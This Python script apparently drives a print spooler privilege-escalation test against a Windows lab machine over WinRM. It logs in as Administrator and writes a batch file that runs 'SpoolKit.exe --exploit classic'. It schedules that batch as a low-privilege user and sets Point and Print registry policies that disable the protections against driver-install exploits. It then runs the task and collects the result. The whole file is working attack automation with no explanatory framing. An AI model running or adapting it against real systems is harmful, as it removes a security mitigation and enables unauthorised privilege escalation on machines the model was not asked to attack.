#!/usr/bin/env python3
import os
import time
import winrm

s = winrm.Session('http://192.168.122.20:5985/wsman', auth=('Administrator', os.environ.get('SPOOLKIT_PASS', '')), transport='ntlm')

# --- write run.bat correctly (triple-quote the PS string) ---
bat_cmd = '''Set-Content -Path C:\\Users\\Public\\run.bat -Value @('@echo off','C:\\SpoolKit.exe --exploit classic > C:\\Users\\Public\\result.txt 2>&1') -Encoding Ascii'''
r = s.run_ps(bat_cmd)
r = s.run_ps('Get-Content C:\\Users\\Public\\run.bat')
print("=== bat content ===")
print(r.std_out.decode(errors='replace'))

# --- (re)create task if missing ---
s.run_ps('schtasks /create /tn "SpoolKitLPE" /tr "C:\\Users\\Public\\run.bat" /sc once /st 23:59 /ru lowpriv /rp $env:SPOOLKIT_LOWPASS /f 2>&1 | Out-Null')

# --- weaken config, run task, capture full result ---
s.run_ps('reg add "HKLM\\Software\\Policies\\Microsoft\\Windows NT\\Printers\\PointAndPrint" /v RestrictDriverInstallationToAdministrators /t REG_DWORD /d 0 /f | Out-Null; reg add "HKLM\\Software\\Policies\\Microsoft\\Windows NT\\Printers\\PointAndPrint" /v NoWarningNoElevationOnInstall /t REG_DWORD /d 1 /f | Out-Null')
s.run_ps('Remove-Item C:\\Users\\Public\\result.txt -ErrorAction SilentlyContinue')
s.run_ps('schtasks /run /tn "SpoolKitLPE" 2>&1 | Out-Null')
time.sleep(15)
r = s.run_ps('Get-Content C:\\Users\\Public\\result.txt -ErrorAction SilentlyContinue')
print("=== lowpriv result.txt (full) ===")
print(r.std_out.decode(errors='replace'))
